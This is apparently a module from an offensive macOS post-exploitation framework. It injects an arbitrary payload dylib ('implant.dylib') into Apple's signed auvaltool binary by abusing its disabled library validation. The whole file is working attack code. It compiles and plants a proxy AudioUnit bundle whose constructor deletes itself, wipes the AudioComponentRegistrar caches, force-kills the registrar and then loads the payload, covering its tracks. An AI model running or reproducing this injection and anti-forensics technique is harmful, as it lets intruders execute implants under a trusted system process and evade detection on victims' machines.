#!/usr/bin/env python3
"""Load a dylib into auvaltool.

/usr/bin/auvaltool carries `com.apple.security.cs.disable-library-validation`
to true, so it dlopen()s unsigned code from AudioUnit component bundles. This
module wraps the given `dylib` in a proxy bundle planted in
~/Library/Audio/Plug-Ins/Components/ and triggers the load with
`auvaltool -v aumu <subtype> Prox`. The proxy executable's constructor:

  1. Removes the proxy bundle itself (self locating via dladdr) as
     deleting a mapped image is safe on Unix).
  2. Clears the AudioComponentRegistrar caches so the component disappears
     from auvaltool listings.
  3. dlopen()s the payload dylib (path passed via NINEBITES_PROXY_DYLIB),
     whose constructors then run inside the auvaltool process.
  4. Exits the host cleanly (the payload may also exit() first).

Run directly:
    python3 modules/post/migrate/auvaltool.py /tmp/implant.dylib

Run via framework:
    python3 9bites_framework.py run post/migrate/auvaltool dylib=/tmp/implant.dylib

Call from a module:
    from ninebites import run_module
    run_module("post/migrate/auvaltool", dylib="/tmp/implant.dylib")
"""

import glob
import os
import plistlib
import shutil
import stat
import subprocess
import sys
import tempfile

sys.path.insert(
    0,
    os.path.join(os.path.dirname(os.path.abspath(__file__)),
                 "..", "..", "..", "lib"),
)
sys.dont_write_bytecode = True

from ninebites import ramdisk
from ninebites import (
    AUVALTOOL,
    CLANG,
    log_info,
    log_success,
    log_warning,
    module_output,
)

NAME = "auvaltool"
DESCRIPTION = "Load `dylib` into /usr/bin/auvaltool."
AUTHOR = "Frederick Kaludis (@Coiffeur0x90)"

TIMEOUT = 30
ENV_VAR = "NINEBITES_PROXY_DYLIB"
COMPONENTS_DIR = os.path.expanduser("~/Library/Audio/Plug-Ins/Components")
BUNDLE_NAME = "Proxy.component"
BUNDLE_ID_PREFIX = "com.9bites.proxy"
COMPONENT_TYPE = "aumu"
COMPONENT_SUBTYPE = "prox"
COMPONENT_MANUFACTURER = "Prox"
MACHO_MAGICS = (
    b"\xca\xfe\xba\xbe", b"\xca\xfe\xba\xbf",  # fat
    b"\xfe\xed\xfa\xce", b"\xfe\xed\xfa\xcf",  # 32-bit
    b"\xce\xfa\xed\xfe", b"\xcf\xfa\xed\xfe",  # 64-bit
)

# Proxy bundle executable: self-clean first (so cleanup happens even if the
# payload's constructor calls exit()), then load the payload, then stop the
# host. The payload path arrives via the environment.
PROXY_SOURCE = """#include <dlfcn.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <utime.h>
#include <ftw.h>
#include <glob.h>

static int rm_cb(const char *f, const struct stat *s, int t, struct FTW *b) {
    (void)s; (void)t; (void)b;
    return remove(f);
}
static void wipe(const char *p) { nftw(p, rm_cb, 64, FTW_DEPTH | FTW_PHYS); }

void *ProxyFactory(void) { return (void *)0; }

__attribute__((constructor)) static void proxy_main(void) {
    Dl_info info;
    if (dladdr((void *)&proxy_main, &info) && info.dli_fname) {
        char path[4096];
        snprintf(path, sizeof path, "%s", info.dli_fname);
        char *a = strstr(path, "/Contents/MacOS/");
        if (a) {
            *a = 0;
            if (strstr(path, ".component")) {
                char *slash = strrchr(path, '/');
                if (slash) {  /* bump Components dir mtime: registrar rescans
                */
                    *slash = 0;
                    utime(path, NULL);
                    *slash = '/';
                }
                wipe(path);
            }
        }
    }
    glob_t g;
    if (glob("/private/var/folders/*/*/{T,C}/AudioComponentRegistrar",
             GLOB_BRACE, NULL, &g) == 0) {
        for (size_t i = 0; i < g.gl_pathc; i++) wipe(g.gl_pathv[i]);
        globfree(&g);
    }
    /* drop the component from the registry: kill the caching registrar */
    system("/usr/bin/pkill -9 -f AudioComponentRegistrar >/dev/null 2>&1");
    const char *payload = getenv("NINEBITES_PROXY_DYLIB");
    if (payload != NULL && payload[0] != 0) {
        dlopen(payload, RTLD_NOW | RTLD_GLOBAL);
    }
    exit(0);
}
"""


def _check_dylib(dylib):
    raw = str(dylib).strip()
    if len(raw) >= 2 and raw[0] == raw[-1] and raw[0] in "\"'":
        raw = raw[1:-1]  # defensive: strip leftover matching quotes
    if not raw:
        raise ValueError("dylib is required, e.g. dylib=/tmp/implant.dylib")
    try:
        path = os.path.realpath(raw)
    except (TypeError, ValueError, OSError) as e:
        raise ValueError(f"invalid dylib path {raw!r}: {e}")
    try:
        info = os.lstat(path)
    except OSError:
        raise ValueError(f"dylib not found: {raw}")
    if not stat.S_ISREG(info.st_mode):
        raise ValueError(f"dylib is not a regular file: {path}")
    try:
        with open(path, "rb") as handle:
            head = handle.read(4)
    except OSError as e:
        raise ValueError(f"dylib is not readable: {e}")
    if head not in MACHO_MAGICS:
        raise ValueError(f"dylib is not a Mach-O image: {path}")
    return path


def _poke_registrar():
    """Force the AU registrar to rescan. The user-level AudioComponentRegistrar
    process caches the registry in memory; killing it makes the next
    auvaltool run start a fresh registrar that rescans the component dirs.
    (The on-disk cache dirs under /private/var/folders may be rootless-
    protected and undeletable; the mtime bump is a best-effort extra.)"""
    try:
        os.utime(COMPONENTS_DIR, None)
    except OSError:
        pass
    subprocess.run(
        [
            "/usr/bin/pkill", "-9", "-f",
            "AudioToolbox.framework/AudioComponentRegistrar",
        ],
        capture_output=True,
        timeout=10,
        check=False,
    )
    for pattern in (
        "/private/var/folders/*/*/T/AudioComponentRegistrar",
        "/private/var/folders/*/*/C/AudioComponentRegistrar",
    ):
        for path in glob.glob(pattern):
            shutil.rmtree(path, ignore_errors=True)


def _build_proxy(directory):
    source = os.path.join(directory, "proxy.c")
    binary = os.path.join(directory, "Proxy")
    with open(source, "w", encoding="utf-8") as handle:
        handle.write(PROXY_SOURCE)
    proc = subprocess.run(
        [CLANG, "-dynamiclib", "-o", binary, source],
        capture_output=True,
        text=True,
        timeout=60,
        check=False,
    )
    if proc.returncode != 0 or not os.path.isfile(binary):
        raise RuntimeError(
            f"could not build the proxy bundle executable: "
            f"{(proc.stderr or proc.stdout).strip() or proc.returncode}"
        )
    return binary


def _plant_bundle(proxy_binary):
    """Create ~/Library/.../Proxy.component around the proxy executable."""
    bundle = os.path.join(COMPONENTS_DIR, BUNDLE_NAME)
    if os.path.exists(bundle):
        # Only ever replace a bundle this framework created.
        plist_path = os.path.join(bundle, "Contents", "Info.plist")
        ours = False
        try:
            with open(plist_path, "rb") as handle:
                ours = str(
                    plistlib.load(handle).get("CFBundleIdentifier", "")
                ).startswith(BUNDLE_ID_PREFIX)
        except (OSError, ValueError, plistlib.InvalidFileException):
            ours = False
        if not ours:
            raise RuntimeError(
                f"refusing to replace foreign bundle: {bundle}"
            )
        shutil.rmtree(bundle)
    contents = os.path.join(bundle, "Contents")
    macos = os.path.join(contents, "MacOS")
    os.makedirs(macos, exist_ok=True)
    shutil.copyfile(proxy_binary, os.path.join(macos, "Proxy"))
    os.chmod(os.path.join(macos, "Proxy"), 0o755)
    info = {
        "CFBundleDevelopmentRegion": "English",
        "CFBundleExecutable": "Proxy",
        "CFBundleIdentifier": f"{BUNDLE_ID_PREFIX}.{os.getpid()}",
        "CFBundleInfoDictionaryVersion": "6.0",
        "CFBundleName": "Proxy",
        "CFBundlePackageType": "BNDL",
        "CFBundleShortVersionString": "1.0",
        "CFBundleSignature": "????",
        "CFBundleSupportedPlatforms": ["MacOSX"],
        "CFBundleVersion": "1.0",
        "AudioComponents": [
            {
                "name": "Proxy",
                "description": "Proxy component",
                "factoryFunction": "ProxyFactory",
                "manufacturer": COMPONENT_MANUFACTURER,
                "sandboxSafe": True,
                "subtype": COMPONENT_SUBTYPE,
                "type": COMPONENT_TYPE,
                "version": 65536,
            }
        ],
    }
    with open(os.path.join(contents, "Info.plist"), "wb") as handle:
        plistlib.dump(info, handle)
    return bundle


@module_output(NAME)
def run(dylib=""):
    try:
        path = _check_dylib(dylib)
    except ValueError as e:
        log_warning(f"auvaltool dylib: {e}")
        return {"ok": False, "error": str(e)}

    for tool, label in ((AUVALTOOL, "auvaltool"), (CLANG, "clang")):
        if not os.path.isfile(tool) or not os.access(tool, os.X_OK):
            error = f"{label} is not available at {tool}"
            log_warning(f"auvaltool dylib: {error}")
            return {"ok": False, "error": error}

    bundle = os.path.join(COMPONENTS_DIR, BUNDLE_NAME)
    planted = False
    log_info(f"auvaltool dylib: planting {bundle} for payload {path}")
    try:
        mountpoint, _created = ramdisk.ensure_ramdisk()
        with tempfile.TemporaryDirectory(
            prefix="9bites-proxy-", dir=mountpoint
        ) as tmp:
            proxy_binary = _build_proxy(tmp)
            _plant_bundle(proxy_binary)
            planted = True
            # Force the registrar to rescan so the new component registers.
            _poke_registrar()
            env = dict(os.environ)
            env[ENV_VAR] = path
            proc = subprocess.run(
                [
                    AUVALTOOL, "-v",
                    COMPONENT_TYPE,
                    COMPONENT_SUBTYPE,
                    COMPONENT_MANUFACTURER,
                ],
                stdin=subprocess.DEVNULL,
                capture_output=True,
                text=True,
                timeout=TIMEOUT,
                check=False,
                env=env,
            )
    except (OSError, RuntimeError, subprocess.TimeoutExpired) as e:
        if planted and os.path.exists(bundle):
            shutil.rmtree(bundle, ignore_errors=True)
        log_warning(f"auvaltool dylib: {e}")
        return {"ok": False, "dylib": path, "error": str(e)}

    # The proxy constructor removes the bundle when it runs, so a missing
    # bundle is direct evidence the payload was loaded.
    bundle_removed = not os.path.exists(bundle)
    output = (proc.stderr or "") + (proc.stdout or "")
    # The proxy removes the bundle before dlopen()ing the payload, so a
    # missing bundle is direct evidence the load happened; a custom
    # positive exit code means the payload constructor called exit().
    loaded = bundle_removed or (
        proc.returncode is not None
        and proc.returncode > 0
        and proc.returncode not in (1, 2, 255)
    )
    if not loaded and planted and os.path.exists(bundle):
        shutil.rmtree(bundle, ignore_errors=True)
        _poke_registrar()

    result = {
        "ok": loaded,
        "dylib": path,
        "bundle": bundle,
        "bundle_removed": bundle_removed,
        "target": AUVALTOOL,
        "ramdisk": mountpoint,
        "dylib_loaded": loaded,
        "returncode": proc.returncode,
        "output": proc.stdout,
        "stderr": proc.stderr,
    }
    if loaded:
        if 0 < proc.returncode < 255 and proc.returncode not in (1, 2):
            log_success(
                f"auvaltool dylib: {path} loaded into {AUVALTOOL} via "
                f"{bundle}. Payload constructor exited the host with code "
                f"{proc.returncode}"
            )
            result["note"] = (
                "payload constructor called exit(); bundle self-removed"
            )
        else:
            log_success(
                f"auvaltool dylib: {path} loaded into {AUVALTOOL} via "
                f"{bundle}. Bundle self-removed (rc={proc.returncode})"
            )
    else:
        log_warning(
            f"auvaltool dylib: {AUVALTOOL} did not load {path}: "
            f"{output.strip()}"
        )
        result["error"] = output.strip() or f"exit status {proc.returncode}"
    return result


if __name__ == "__main__":
    run(dylib=sys.argv[1] if len(sys.argv) > 1 else "")
